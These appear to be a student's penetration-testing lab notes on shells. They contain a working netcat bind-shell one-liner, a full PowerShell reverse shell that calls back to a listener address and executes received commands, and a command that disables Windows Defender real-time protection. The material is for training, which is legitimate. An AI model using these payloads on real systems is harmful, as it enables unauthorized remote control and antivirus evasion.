A shell is a program that provides a computer user with an interface to input instructions to the system.

**Shell Validation From  'PS'**

```shell-session
fid19@htb[/htb]$ ps

    PID TTY          TIME CMD
   4232 pts/1    00:00:00 bash
  11435 pts/1    00:00:00 ps
```


### **Bind Shells**

With a bind shell, the target system has a listener started and awaits a connection from a pen tester's system (attack box).

```shell-session

rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l 10.129.41.200 7777 > /tmp/f

```

### Reverse Shells

With a reverse shell, the attack box will have a listener running, and the target will need to initiate the connection

https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md

```cmd-session
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

**Disable AV**

```powershell
Set-MpPreference -DisableRealtimeMonitoring $true
```


## Introduction to Payloads

https://github.com/samratashok/nishang/tree/master
### Nishang is a framework and collection of scripts and payloads which enables usage of PowerShell for offensive security, penetration testing and red teaming. Nishang is useful during all phases of penetration testing.